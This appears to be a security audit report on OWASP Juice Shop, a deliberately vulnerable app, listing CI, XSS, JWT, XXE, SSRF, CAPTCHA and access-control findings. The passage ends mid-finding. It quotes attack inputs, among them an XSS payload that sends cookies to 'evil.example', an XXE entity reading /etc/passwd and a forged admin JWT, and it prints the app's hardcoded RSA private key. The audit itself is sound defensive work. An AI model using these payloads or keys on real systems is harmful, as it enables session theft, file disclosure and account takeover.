
## .github/workflows/ci.yml

### [HIGH] Repository secrets exposed to untrusted pull-request code
- **File**: `.github/workflows/ci.yml:158`
- **CWE**: CWE-522
- **Evidence**:
```
        - name: "Execute integration tests"
          if: github.repository == 'juice-shop/juice-shop' || (...)
          uses: nick-fields/retry@ad984534de44a9489a53aefd81eb77f87c70dc60 #v4.0.0
          env:
            NODE_ENV: test
            ALCHEMY_API_KEY: ${{ secrets.ALCHEMY_API_KEY }}
```
```
        - name: "Execute end-to-end tests"
          uses: cypress-io/github-action@c541a95ea92d9239347a2355f2e895cd4b3f8060 #v7.4.6
          ...
          env:
            SOLUTIONS_WEBHOOK: ${{ secrets.E2E_SOLUTIONS_WEBHOOK }}
            ALCHEMY_API_KEY: ${{ secrets.ALCHEMY_API_KEY }}
            CYPRESS_RECORD_KEY: ${{ secrets.CYPRESS_RECORD_KEY }}
            GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
```
- **Explanation**: The workflow triggers on `pull_request` and the `api-test` and `e2e-test` jobs inject repository secrets (`ALCHEMY_API_KEY`, `E2E_SOLUTIONS_WEBHOOK`, `CYPRESS_RECORD_KEY`, `GITHUB_TOKEN`) into the environment of jobs that execute code from the pull request branch (`npm ci` with install scripts enabled, `npm start`, Cypress specs). For pull requests opened from branches inside the repository (or any context where GitHub provides the secrets), an attacker-controlled PR can simply read/exfiltrate these secrets from the environment (e.g. via a modified `postinstall` script, a modified test file, or a modified `package.json` script). The result is disclosure of API keys, the Cypress record key, the Slack/Discord webhook and the repository token. Secrets should not be provided to jobs that run untrusted PR code; use `pull_request_target` with strict separation, or gate secret usage behind a trusted-label/approval condition.

### [MEDIUM] Third-party action pinned to a mutable tag instead of a commit SHA
- **File**: `.github/workflows/ci.yml:198`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Publish coverage to Coveralls"
          uses: coverallsapp/github-action@v2
          with:
            github-token: ${{ secrets.GITHUB_TOKEN }}
```
- **Explanation**: Every other action in this workflow is pinned to a full commit SHA, but `coverallsapp/github-action` is referenced by the mutable `v2` tag. The upstream repository owner (or anyone who compromises it) can repoint the tag to a malicious commit, which then executes with the `GITHUB_TOKEN` and write access to the repository. Pin it to a specific commit SHA like the other actions.

### [MEDIUM] Remote script piped directly into a shell for CLI installation
- **File**: `.github/workflows/ci.yml:352`
- **CWE**: CWE-494
- **Evidence**:
```
        - name: "Install Heroku CLI"
          run: curl https://cli-assets.heroku.com/install.sh | sh
```
- **Explanation**: The Heroku CLI installer is downloaded over the network and executed without any integrity verification (no checksum/signature check, no pinned version). A compromise of the CDN/host, a MITM on a non-pinned endpoint, or a malicious upstream release results in arbitrary code execution in the CI runner, which in this job has access to `secrets.HEROKU_API_KEY` and can deploy malicious code to the production Heroku app. Download the script, verify a published checksum, and then execute it.

## Dockerfile

_No vulnerabilities found._

## ctf.key

### [MEDIUM] Hardcoded secret key committed to source control
- **File**: `ctf.key:1`
- **CWE**: CWE-798
- **Evidence**:
```
   1  TRwzkRJnHOTckssAeyJbysWgP!Qc2T
```
- **Explanation**: The file `ctf.key` contains a plaintext secret value stored directly in the repository. Any value placed in a dedicated `.key` file is typically used as a cryptographic key, API token, or password (e.g., for signing/encryption, JWT HMAC verification, or service authentication). Because it is committed to version control, it is exposed to everyone with repository read access, to CI/CD logs and build artifacts that copy the working tree, and to any backup or mirror of the repository. The secret cannot be rotated without rewriting history, and it must be treated as compromised: it should be revoked/rotated, removed from the repository history, and injected at runtime via a secrets manager or environment variable. If this key is used to sign or verify tokens, an attacker can forge valid tokens or decrypt protected data.

## data/static/securityQuestions.yml

### [MEDIUM] Knowledge-based password recovery using publicly discoverable information
- **File**: `data/static/securityQuestions.yml:1-29`
- **CWE**: CWE-640 (Weak Password Recovery Mechanism)
- **Evidence**:
```
  - # vuln-code-snippet neutral-line resetPasswordBjoernOwaspChallenge
    question: 'Name of your favorite pet?' # vuln-code-snippet vuln-line resetPasswordBjoernOwaspChallenge
  -
    question: "Last name of dentist when you were a teenager? (Do not include 'Dr.')"
  - # vuln-code-snippet neutral-line resetPasswordBjoernChallenge
    question: 'Your ZIP/postal code when you were a teenager?' # vuln-code-snippet vuln-line resetPasswordBjoernChallenge
  - # vuln-code-snippet neutral-line resetPasswordBenderChallenge
    question: 'Company you first work for as an adult?' # vuln-code-snippet vuln-line resetPasswordBenderChallenge
  -
    question: 'Your favorite movie?' # vuln-code-snippet vuln-line resetPasswordUvoginChallenge
```
- **Explanation**: The password-reset flow relies on security questions whose answers are not secret: favorite movie, favorite book, favorite pet, first employer, ZIP code, mother's maiden name, and parents' birth dates are all obtainable from public social-media profiles, genealogy sites (Ancestry, MyHeritage), obituaries, and data-broker records. An attacker who targets a known username can enumerate these answers (often only a handful of plausible values per question) and complete the account-recovery flow to take over the account, bypassing the password entirely. This is the classic OWASP "security questions" weakness; the file also contains no mechanism (e.g., answer hashing with a salt, rate limiting, or a required second factor) to mitigate guessing. Recovery should instead use a verified email/SMS one-time token or a recovery code.

## frontend/src/app/about/about.component.ts

### [HIGH] Stored XSS via unsanitized feedback comments passed to `bypassSecurityTrustHtml`
- **File**: `frontend/src/app/about/about.component.ts:117-127`
- **CWE**: CWE-79
- **Evidence**:
```ts
feedbacks[i].comment = `<figcaption><p class="feedback-comment">${
  feedbacks[i].comment
}</p><div class="feedback-stars">(${this.stars[feedbacks[i].rating]})</div></figcaption>`
feedbacks[i].comment = this.sanitizer.bypassSecurityTrustHtml(
  feedbacks[i].comment
)

this.galleryRef.addImage({
  src: this.images[i % this.images.length],
  args: feedbacks[i].comment
})
```
- **Explanation**: The feedback `comment` is fully attacker-controlled content submitted by any (even unauthenticated) user through the feedback API. It is concatenated into an HTML string and then explicitly marked as trusted with `DomSanitizer.bypassSecurityTrustHtml()`, which disables Angular's built-in HTML sanitization for that value. The result is rendered in the gallery slideshow on the About page, so a payload such as `<img src=x onerror=alert(document.cookie)>` or `<script>` executes in the browser of every visitor who opens the About page. This yields stored XSS: session/token theft, CSRF-token exfiltration, and account takeover of any user (including admins) who views the page. The fix is to sanitize the comment (e.g. `sanitizer.sanitize(SecurityContext.HTML, ...)`) or render it as plain text rather than bypassing the sanitizer.

## frontend/src/app/administration/administration.component.ts

### [HIGH] Stored XSS via `bypassSecurityTrustHtml` on user-supplied feedback comments
- **File**: `frontend/src/app/administration/administration.component.ts:92`
- **CWE**: CWE-79
- **Evidence**:
```ts
for (const feedback of this.feedbackDataSource) {
  feedback.comment = this.sanitizer.bypassSecurityTrustHtml(feedback.comment)
}
```
- **Explanation**: `bypassSecurityTrustHtml` tells Angular's `DomSanitizer` to skip sanitization, so the raw feedback comment is rendered as HTML by the template (e.g. via `[innerHTML]`). Feedback comments are fully attacker-controlled content submitted by any user through the feedback API. An attacker submits a comment such as `<img src=x onerror="fetch('https://evil.example/steal?c='+document.cookie)">`; when an administrator opens the Administration page, the payload executes in the admin's browser context. This allows session/token theft, CSRF-token exfiltration, and arbitrary actions performed with the administrator's privileges (e.g. deleting users, creating new admin accounts). The same pattern is applied to `user.email` at line 74, which also bypasses sanitization of server-provided data.

## frontend/src/app/app.guard.ts

### [MEDIUM] Client-side authorization based on unverified, attacker-controlled JWT claims
- **File**: `frontend/src/app/app.guard.ts:52-60`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
  canActivate () {
    const payload = this.loginGuard.tokenDecode()
    if (payload?.data && payload.data.role === roles.admin) {
      return true
    } else {
      this.loginGuard.forbidRoute()
      return false
    }
  }
```
- **Explanation**: `jwtDecode()` (line 33-44) only base64-decodes the token; it performs no signature/issuer/audience verification, and the token is read straight from `localStorage`, which is fully attacker-writable. An attacker can craft an arbitrary JWT (e.g. `{"data":{"role":"admin"}}`, base64url-encoded) and set it via `localStorage.setItem('token', ...)` in the browser console or via any XSS/HTML-injection point. `AdminGuard`/`AccountingGuard` then decode the forged payload and grant access to the admin/accounting routes, exposing privileged UI functionality and any data the frontend fetches with the forged token. The same pattern applies to `LoginGuard` (line 17-24), where the mere presence of any string in `localStorage.token` is treated as a valid session. Security decisions must be enforced server-side; here the only role check is a client-side cosmetic gate that can be trivially bypassed.

### [MEDIUM] Authentication token stored in localStorage, exfiltrable by any XSS
- **File**: `frontend/src/app/app.guard.ts:18`
- **CWE**: CWE-922 (Insecure Storage of Sensitive Information)
- **Evidence**:
```
    if (localStorage.getItem('token')) {
      return true
```
- **Explanation**: The session/JWT is persisted in `localStorage`, which is readable and writable by any JavaScript running in the origin. Any XSS or HTML/attribute injection flaw elsewhere in the application allows an attacker to read `localStorage.getItem('token')` and exfiltrate the session token for full account takeover (including admin tokens). Tokens should be kept in `HttpOnly`, `Secure`, `SameSite` cookies so that script cannot access them.

## frontend/src/app/app.routing.ts

### [MEDIUM] Hardcoded / obfuscated access token embedded in client-side route matcher
- **File**: `frontend/src/app/app.routing.ts:306`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
  if (path.match((token1(25, 184, 174, 179, 182, 186) + (36669).toString(36).toLowerCase() + token2(13, 144, 87, 152, 139, 144, 83, 138) + (10).toString(36).toLowerCase()))) { // vuln-code-snippet vuln-line tokenSaleChallenge
    return ({ consumed: url })
  }
```
with the de-obfuscation helpers:
```
export function token1 (...args: number[]) {
  const L = Array.prototype.slice.call(args)
  const D = L.shift()
  return L.reverse().map(function (C, A) {
    return String.fromCharCode(C - D - 45 - A)
  }).join('')
}
```
- **Explanation**: The route matcher that gates the token-sale page (`TokenSaleComponent`) compares the requested URL segment against a secret that is fully reconstructed in the shipped JavaScript bundle. The obfuscation (`token1`/`token2` char-code arithmetic plus base-36 literals) is trivially reversible — evaluating the expressions yields the literal string `token<0xFFEE>sal e-icoe<0xFFFF>a` — so any user can recover the token by reading the bundle or running the same arithmetic in the console. Because the check is performed entirely client-side, an attacker can simply request the matching URL (or call the matcher directly) to reach the token-sale functionality without any server-side authorization, defeating the intended access restriction. Any secret used for gating a privileged route must be validated server-side; client-side string comparison of an embedded secret provides no protection.

## frontend/src/app/search-result/search-result.component.ts

### [HIGH] Reflected XSS via search query parameter bypasses Angular sanitization
- **File**: `frontend/src/app/search-result/search-result.component.ts:146`
- **CWE**: CWE-79
- **Evidence**:
```typescript
this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam) // vuln-code-snippet vuln-line localXssChallenge xssBonusChallenge
```
- **Explanation**: The `q` query parameter is taken directly from the URL and marked as trusted HTML with `bypassSecurityTrustHtml`, which disables Angular's built-in XSS sanitization. The value is bound into the template (as `searchValue`, a `SafeHtml`), so any attacker-supplied markup such as `<img src=x onerror=alert(document.cookie)>` is rendered as live HTML/JS in the victim's browser. A crafted link `/#/search?q=<script>...</script>` (or an injected link in a third-party page) executes arbitrary script in the origin of the application, allowing theft of the JWT stored in `localStorage` (see `isLoggedIn()` at line 208), session hijacking, and account takeover.

### [HIGH] Stored XSS via product description bypasses Angular sanitization
- **File**: `frontend/src/app/search-result/search-result.component.ts:113`
- **CWE**: CWE-79
- **Evidence**:
```typescript
trustProductDescription (tableData: any[]) {
  for (let i = 0; i < tableData.length; i++) {
    tableData[i].description = this.sanitizer.bypassSecurityTrustHtml(tableData[i].description)
  }
}
```
- **Explanation**: Product descriptions fetched from the backend are trusted as raw HTML without any sanitization. If an attacker (or a compromised/privileged product-creation path) can set a product description containing `<img src=x onerror=...>` or `<script>` payloads, that payload is rendered unescaped for every user browsing the search results, resulting in persistent stored XSS. The payload executes in each visitor's browser, enabling cookie/localStorage token theft, CSRF-token exfiltration, and privilege escalation (e.g., performing admin actions). Sanitizing with `DomSanitizer.sanitize(SecurityContext.HTML, ...)` instead of bypassing it would remove the vulnerability.

## lib/insecurity.ts

### [CRITICAL] Hardcoded RSA private key committed in source
- **File**: `lib/insecurity.ts:21`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
const privateKey = '-----BEGIN RSA PRIVATE KEY-----\r\nMIICXAIBAAKBgQDNwqLEe9wgTXCbC7+RPdDbBbeqjdbs4kOPOIGzqLpXvJXlxxW8iMz0EaM4BKUqYsIa+ndv3NAn2RxCd5ubVdJJcX43zO6Ko0TFEZx/65gY3BE0O6syCEmUP4qbSd6exou/F+WTISzbQ5FBVPVmhnYhG/kpwt/cIxK5iUn5hm+4tQIDAQABAoGBAI+8xiPoOrA+KMnG/T4jJsG6TsHQcDHvJi7o1IKC/hnIXha0atTX5AUkRRce95qSfvKFweXdJXSQ0JMGJyfuXgU6dI0TcseFRfewXAa/ssxAC+iUVR6KUMh1PE2wXLitfeI6JLvVtrBYswm2I7CtY0q8n5AGimHWVXJPLfGV7m0BAkEA+fqFt2LXbLtyg6wZyxMA/cnmt5Nt3U2dAu77MzFJvibANUNHE4HPLZxjGNXN+a6m0K6TD4kDdh5HfUYLWWRBYQJBANK3carmulBwqzcDBjsJ0YrIONBpCAsXxk8idXb8jL9aNIg15Wumm2enqqObahDHB5jnGOLmbasizvSVqypfM9UCQCQl8xIqy+YgURXzXCN+kwUgHinrutZms87Jyi+D8Br8NY0+Nlf+zHvXAomD2W5CsEK7C+8SLBr3k/TsnRWHJuECQHFE9RA2OP8WoaLPuGCyFXaxzICThSRZYluVnWkZtxsBhW2W8z1b8PvWUE7kMy7TnkzeJS2LSnaNHoyxi7IaPQUCQCwWU4U+v4lD7uYBw00Ga/xt+7+UqFPlPVdz1yyr4q24Zxaw0LgmuEvgU5dycq8N7JxjTubX0MIRR+G9fmDBBl8=\r\n-----END RSA PRIVATE KEY-----'
```
- **Explanation**: The signing key for all JWTs is embedded in the repository. Anyone with access to the source (or the public image) can forge arbitrary JWTs, including tokens with `role: 'admin'`, and thereby fully bypass authentication and authorization for every endpoint that relies on `authorize()`/`isAuthorized()`.

### [HIGH] Open redirect via substring-based allowlist check
- **File**: `lib/insecurity.ts:133-139`
- **CWE**: CWE-601 (URL Redirection to Untrusted Site)
- **Evidence**:
```
export const isRedirectAllowed = (url: string) => {
  let allowed = false
  for (const allowedUrl of redirectAllowlist) {
    allowed = allowed || url.includes(allowedUrl)
  }
  return allowed
}
```
- **Explanation**: The check only tests whether the attacker-supplied URL *contains* an allowlisted string, and does not validate the host. A URL such as `https://evil.com/redirect?next=https://github.com/juice-shop/juice-shop` or `https://github.com.evil.tld/x` passes the check and is used as a redirect target, enabling phishing / credential harvesting via trusted-looking links.

### [MEDIUM] Weak MD5 hashing used for security-sensitive data
- **File**: `lib/insecurity.ts:41`
- **CWE**: CWE-328 (Use of Weak Hash)
- **Evidence**:
```
export const hash = (data: string) => crypto.createHash('md5').update(data).digest('hex')
```
- **Explanation**: MD5 is a fast, broken hash with no salt; it is used to derive security-relevant values (e.g. password/secret digests). Attackers can trivially brute-force or rainbow-table preimage it, and MD5 collisions are practical.

### [MEDIUM] Hardcoded HMAC secret
- **File**: `lib/insecurity.ts:42`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
export const hmac = (data: string) => crypto.createHmac('sha256', 'pa4qacea4VK9t9nGv7yZtwmj').update(data).digest('hex')
```
- **Explanation**: The HMAC key is a constant in the source, so anyone knowing it can forge valid HMAC values for any input, defeating the integrity protection the HMAC is meant to provide.

### [MEDIUM] Incomplete HTML sanitization allows XSS
- **File**: `lib/insecurity.ts:59`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```
export const sanitizeLegacy = (input = '') => input.replace(/<(?:\w+)\W+?[\w]/gi, '')
```
- **Explanation**: The regex only strips a single tag-like pattern and is trivially bypassed, e.g. `<img src=x onerror=alert(1)>` (no whitespace before the attribute), `<svg/onload=alert(1)>`, or nested/overlapping tags such as `<<script>script>alert(1)<</script>/script>`. Any output passed through `sanitizeLegacy` remains attacker-controlled and can execute script in the victim's browser.

### [LOW] Authentication cookie set without security attributes
- **File**: `lib/insecurity.ts:186-196`
- **CWE**: CWE-614 (Sensitive Cookie Without 'Secure' Flag)
- **Evidence**:
```
res.cookie('token', token)
```
- **Explanation**: The session/JWT cookie is issued without `secure`, `httpOnly`, or `sameSite` options, so it can be transmitted over plain HTTP and read by JavaScript, enabling token theft over an unencrypted network or via XSS.

## lib/utils.ts

### [MEDIUM] Unrestricted outbound HTTP fetch with redirect following (potential SSRF / resource exhaustion)
- **File**: `lib/utils.ts:115`
- **CWE**: CWE-918
- **Evidence**:
```
const download = async (url: string, options: DownloadOptions, redirectsLeft = 10): Promise<Buffer> => {
  return await new Promise((resolve, reject) => {
    const client = url.startsWith('https:') ? https : http
    client.get(url, { agent: options.agent }, (res) => {
      const status = res.statusCode ?? 0
      if (status >= 300 && status < 400 && res.headers.location) {
        res.resume()
        if (redirectsLeft > 0) {
          download(new URL(res.headers.location, url).toString(), options, redirectsLeft - 1).then(resolve, reject)
        } else {
          reject(new Error('Too many redirects'))
        }
      } else if (status < 200 || status >= 300) {
        res.resume()
        reject(new Error(`Response code ${status}`))
      } else {
        const chunks: Buffer[] = []
        res.on('data', (chunk: Buffer) => chunks.push(chunk))
        res.on('end', () => resolve(Buffer.concat(chunks)))
        res.on('error', reject)
      }
    }).on('error', reject)
  })
}
```
- **Explanation**: The helper performs a server-side GET on any URL it is given and blindly follows up to 10 redirects to any host/scheme, with no allow-list of hosts, no blocking of private/link-local/loopback ranges (e.g. `http://127.0.0.1`, `http://169.254.169.254/`, `http://[::1]`), and no protocol restriction beyond `http`/`https` selection. Any call site that passes a user-influenced URL (directly or via a redirect target) turns the server into a request proxy, allowing internal service/port scanning and retrieval of cloud metadata credentials. In addition there is no request timeout and no cap on the response size, so a slow or endless response can hold the event loop and exhaust memory (`Buffer.concat(chunks)`), enabling denial of service. The same weakness is exposed through the exported `downloadToFile` wrapper, which additionally writes the fetched content to disk at `dest`.

## lib/xml.ts

### [HIGH] XML External Entity (XXE) injection — external entities and DTD loading explicitly enabled
- **File**: `lib/xml.ts:35`
- **CWE**: CWE-611
- **Evidence**:
```
const option = libxml2.ParseOption.XML_PARSE_NOENT | libxml2.ParseOption.XML_PARSE_DTDLOAD | libxml2.ParseOption.XML_PARSE_NOBLANKS | libxml2.ParseOption.XML_PARSE_NOCDATA
```
```
const { xmlRegisterFsInputProviders } = await dynamicImport('libxml2-wasm/lib/nodejs.mjs')
xmlRegisterFsInputProviders()
```
- **Explanation**: `XML_PARSE_NOENT` substitutes entity references and `XML_PARSE_DTDLOAD` loads external DTDs, while `xmlRegisterFsInputProviders()` registers the host filesystem as a resolver for `file://` URIs. Any attacker-supplied XML (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`) is parsed with entity substitution enabled, so the file contents are read and echoed back in the returned document. This allows local file disclosure (credentials, `/proc/self/environ`, source code) and, with `http://` SYSTEM identifiers, SSRF to internal services. The comment states this is intentional for the XXE challenge, but as shipped the parser is unsafe for any input that is not strictly trusted.

### [MEDIUM] Entity-expansion (billion laughs) denial of service — `vm` timeout cannot interrupt the WASM parser
- **File**: `lib/xml.ts:38`
- **CWE**: CWE-776
- **Evidence**:
```
const xmlDoc = vm.runInContext('libxml2.XmlDocument.fromString(data, { option })', sandbox, { timeout: timeoutMs })
```
- **Explanation**: The `timeout` option of `vm.runInContext` only bounds synchronous *JavaScript* execution; the actual parsing happens inside the WASM module, which runs as a single native call and is not interruptible by the V8 watchdog. A payload such as `<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;...">...]>` with nested entities therefore expands fully in native code, consuming CPU and memory (and the WASM heap) until the process is killed or the host is starved. The claimed protection ("entity-expansion bombs surface as a 'Script execution timed out' error") does not hold, so a small attacker-controlled XML body can cause an effective DoS of the Node process.

## models/basket.ts

_No vulnerabilities found._

## models/captcha.ts

_No vulnerabilities found._

## models/imageCaptcha.ts

### [LOW] Captcha answer stored in cleartext in the database
- **File**: `models/imageCaptcha.ts:35`
- **CWE**: CWE-312
- **Evidence**:
```
        image: DataTypes.STRING,
        answer: DataTypes.STRING,
```
- **Explanation**: The expected captcha solution is persisted as a plain, unhashed string in the `ImageCaptchas` table. Any actor able to read the database (SQL injection elsewhere, a leaked backup, an over-permissive DB role, or a read-only replica) can retrieve the plaintext answer for every outstanding captcha and solve it directly, defeating the anti-automation control the captcha is meant to provide. Storing a salted hash (e.g. SHA-256 of the answer plus a per-row salt) instead of the raw value would remove the cleartext exposure while still allowing verification.

## models/user.ts

_No vulnerabilities found._

## package.json

### [MEDIUM] Outdated `sanitize-html` (1.4.2) with known XSS-filter bypass CVEs
- **File**: `package.json:135`
- **CWE**: CWE-1395 / CWE-79 (Dependency with Known Vulnerabilities)
- **Evidence**:
```
    "sanitize-html": "1.4.2",
```
- **Explanation**: The dependency is pinned to an exact, very old version (1.4.2, released 2019) instead of using a caret range like every other runtime dependency. This version is affected by multiple published advisories: CVE-2021-26539 (improper handling of `script`/`style`/`noscript`/`textarea`/`title` tags allowing XSS bypass), CVE-2021-26540 (improper handling of HTML entities allowing bypass), and CVE-2021-26541 (improper handling of `noscript` in `allowedTags` allowing bypass). Any server-side HTML sanitization performed with this library (e.g. for user-supplied product reviews, comments, or profile data) can be bypassed with crafted payloads such as `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`, resulting in stored XSS in the application's origin. The version should be upgraded to a current release (>= 2.x) and the pin removed.

## routes/2fa.ts

### [MEDIUM] TOTP codes are replayable and unrate-limited, allowing second-factor bypass
- **File**: `routes/2fa.ts:31`
- **CWE**: CWE-294 (Authentication Bypass by Capture-replay) / CWE-307 (Improper Restriction of Excessive Authentication Attempts)
- **Evidence**:
```
const isValid = verifySync({ secret: user.totpSecret, token: totpToken, epochTolerance: 30 }).valid
```
- **Explanation**: The TOTP check accepts any code from a ±30 second window (i.e. up to 60 seconds of valid codes) and performs no tracking of previously used codes. A code that is observed once (shoulder surfing, phishing proxy, log leak, or a malicious authenticator app) can be replayed repeatedly during that window to obtain a fresh session token for the account, and the same code can be used to authenticate multiple times. In addition, there is no rate limiting or lockout on this endpoint, so an attacker who already holds a valid `tmpToken` (e.g. after a successful password step) can brute-force the 6-digit TOTP space (1,000,000 combinations, each valid for a 60-second window) to complete the second factor. The fix is to use `epochTolerance: 0` (or a very small window), record and reject already-consumed time-steps/codes, and apply rate limiting/lockout to the verification endpoint.

## routes/appConfiguration.ts

### [MEDIUM] Incomplete redaction of sensitive configuration exposed to unauthenticated clients
- **File**: `routes/appConfiguration.ts:11-15`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```ts
const safeConfig = structuredClone(config.util.toObject(config))
if (safeConfig.application?.chatBot) {
  delete safeConfig.application.chatBot.llmApiUrl
}
res.json({ config: safeConfig })
```
- **Explanation**: The handler serializes the *entire* configuration tree (`config.util.toObject(config)`) and returns it as JSON. This route is mounted on the public `/rest/config` endpoint, so any anonymous client can retrieve it. The only sanitization performed is the deletion of a single hard-coded key (`application.chatBot.llmApiUrl`); the redaction is a blacklist of one path rather than an allow-list. Any other secret-bearing entry that is present in the configuration (e.g. additional chatbot/LLM credentials such as an API key/token, `security.*` values, OAuth client secrets, service account keys, or environment-overridden values merged into the config object) is copied verbatim into the response. Because the config object is populated from the environment/`config` package at runtime, adding a new secret to the configuration automatically leaks it to unauthenticated users with no code change required — the protection is fragile and fails open. The safe approach is to build an explicit allow-list of publicly consumable configuration keys (or recursively strip all known secret fields) before serializing.

## routes/basket.ts

### [MEDIUM] Broken access control / IDOR on basket retrieval (any user can read another user's basket)
- **File**: `routes/basket.ts:19`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-284
- **Evidence**:
```
const id = req.params.id
const basket = await BasketModel.findOne({ where: { id }, include: [{ model: ProductModel, paranoid: false, as: 'Products' }] })
...
res.json(utils.queryResultToJson(basket))
```
- **Explanation**: The handler looks the basket up solely by the attacker-supplied `id` path parameter and never verifies that the basket belongs to the authenticated caller (`security.authenticatedUsers.from(req).bid`). Any logged-in user (and, depending on route mounting, potentially unauthenticated requests) can enumerate basket IDs and retrieve another user's basket contents, including product names, quantities, prices and totals — leaking other customers' purchase data. The `challengeUtils.solveIf(challenges.basketAccessChallenge, ...)` block confirms the condition is intentionally detected as "basket of another user accessed", i.e. the endpoint is deliberately exploitable; the fix is to scope the query to the caller's own basket (e.g. `where: { id, UserId: user.id }`) and return 403/404 otherwise.

## routes/captcha.ts

### [MEDIUM] CAPTCHA answer disclosed to the client in the response body
- **File**: `routes/captcha.ts:24-31`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-804 (Guessable CAPTCHA)
- **Evidence**:
```
  const captcha = {
    captchaId,
    captcha: expression,
    answer
  }
  const captchaInstance = CaptchaModel.build(captcha)
  await captchaInstance.save()
  res.json(captcha)
```
- **Explanation**: The serialized object sent to the client contains the `answer` field alongside the challenge. Any caller of `GET /rest/captcha` receives the solved value, so the CAPTCHA can be trivially bypassed by reading `answer` from the JSON response and posting it back to the verification endpoint. This defeats the anti-automation control entirely (e.g. brute-force/automated login or feedback abuse), since no image/session-bound challenge is required. The `answer` should be persisted server-side only and never included in the response payload.

### [LOW] CAPTCHA challenge generated with non-cryptographic PRNG
- **File**: `routes/captcha.ts:14-19`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```
  const firstTerm = Math.floor((Math.random() * 10) + 1)
  ...
  const firstOperator = operators[Math.floor((Math.random() * 3))]
```
- **Explanation**: `Math.random()` is a predictable, non-cryptographic PRNG. Combined with the fact that the answer is also returned to the client, an attacker can predict or simply read the solution, making the CAPTCHA ineffective as an anti-bot measure. A CSPRNG (`crypto.randomInt`) should be used for challenge generation.

### [LOW] Non-atomic CAPTCHA identifier allows request/answer race and ID guessing
- **File**: `routes/captcha.ts:11`, `routes/captcha.ts:37`
- **CWE**: CWE-362 (Concurrent Execution Using Shared Resource with Improper Synchronization)
- **Evidence**:
```
  const captchaId = req.app.locals.captchaId++
  ...
  const captcha = await CaptchaModel.findOne({ where: { captchaId: req.body.captchaId } })
```
- **Explanation**: The counter increment is not atomic and the identifier is a small sequential integer, so concurrent requests can receive duplicate IDs and the verification lookup can match a different CAPTCHA than the one the client solved. Sequential IDs also let an attacker enumerate and reuse previously solved CAPTCHA records (the rows are never expired or deleted), weakening the one-time-use property of the challenge.

## routes/changePassword.ts

### [MEDIUM] Password change accepts credentials in the query string
- **File**: `routes/changePassword.ts:14-17`
- **CWE**: CWE-598
- **Evidence**:
```
  const currentPassword = query.current as string
  const newPassword = query.new as string
  const newPasswordInString = newPassword?.toString()
  const repeatPassword = query.repeat
```
- **Explanation**: The current password, the new password and its repetition are read from the URL query string instead of the request body. Query strings are routinely persisted in access logs, proxy/CDN logs, browser history, Referer headers and monitoring/APM traces. Anyone able to read those logs (log aggregation systems, shared proxies, browser history on a shared machine) recovers the plaintext current and new passwords, enabling account takeover. The endpoint should read these values from `req.body` (or at minimum from headers) and never place secrets in the URL.

### [MEDIUM] Password can be changed without verifying the current password
- **File**: `routes/changePassword.ts:39-42`
- **CWE**: CWE-620
- **Evidence**:
```
      if (currentPassword && security.hash(currentPassword) !== loggedInUser.data.password) {
        res.status(401).send(res.__('Current password is not correct.'))
        return
      }
```
- **Explanation**: The verification of the current password is only performed when the `current` parameter is supplied. An attacker who obtains a victim's session token (e.g. via the XSS challenges, session fixation, or a leaked `Authorization` header) can simply omit `current` and set `new`/`repeat` to any value, taking over the account without ever knowing the existing password. The check should be mandatory (reject requests where the current password is absent) for all users except where an explicit, separately authorized reset flow applies.

### [LOW] Password hash exposed in the API response
- **File**: `routes/changePassword.ts:56`
- **CWE**: CWE-200
- **Evidence**:
```
        res.json({ user })
```
- **Explanation**: The full user model is serialized back to the client, which includes the stored password hash (and other sensitive attributes such as email/totp secret depending on the model definition). Returning the hash to the client leaks it to the browser and to any downstream logging of responses, giving an attacker offline cracking material for the account. The response should be limited to non-sensitive fields (e.g. `{ id, email }`).

## routes/chat.ts

### [HIGH] User identity derived from an unverified JWT (IDOR / authentication bypass)
- **File**: `routes/chat.ts:42-47`
- **CWE**: CWE-345 (Insufficient Verification of Data Authenticity) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ts
export async function getUserId (req: Request): Promise<number | undefined> {
  const token = utils.jwtFrom(req)
  if (!token) return undefined
  const decoded = security.decode(token) as { data?: { id?: number } } | undefined
  return decoded?.data?.id
}
```
- **Explanation**: `security.decode` in Juice Shop is a plain `jwt.decode()` — it does **not** verify the signature, expiry or issuer. The decoded `id` is then used as the authenticated principal for the `getOrderById` tool (line 160) and to look up the username injected into the system prompt (line 193). An attacker can craft a token with an arbitrary `data.id` (e.g. `{"data":{"id":1,"role":"customer"}}`, base64url-encoded without a valid signature) and pass it in the `Authorization`/`Bearer` header. The server then treats the attacker as that user, allowing retrieval of another customer's order details (name, address, payment data) and impersonation in the chat session. The same unverified decode is used for the role check at line 224, so the `role !== roles.admin` guard is also forgeable.

### [MEDIUM] Broken access control: order ownership checked against a masked e-mail
- **File**: `routes/chat.ts:166-172`
- **CWE**: CWE-863 (Incorrect Authorization)
- **Evidence**:
```ts
const maskedEmail = user.email ? user.email.replace(/[aeiou]/gi, '*') : undefined
const order = await db.ordersCollection.findOne({ orderId })

if (!order) return { error: 'Order not found' }
if (order.email !== maskedEmail) return { error: 'Order does not belong to the current customer' }

return order
```
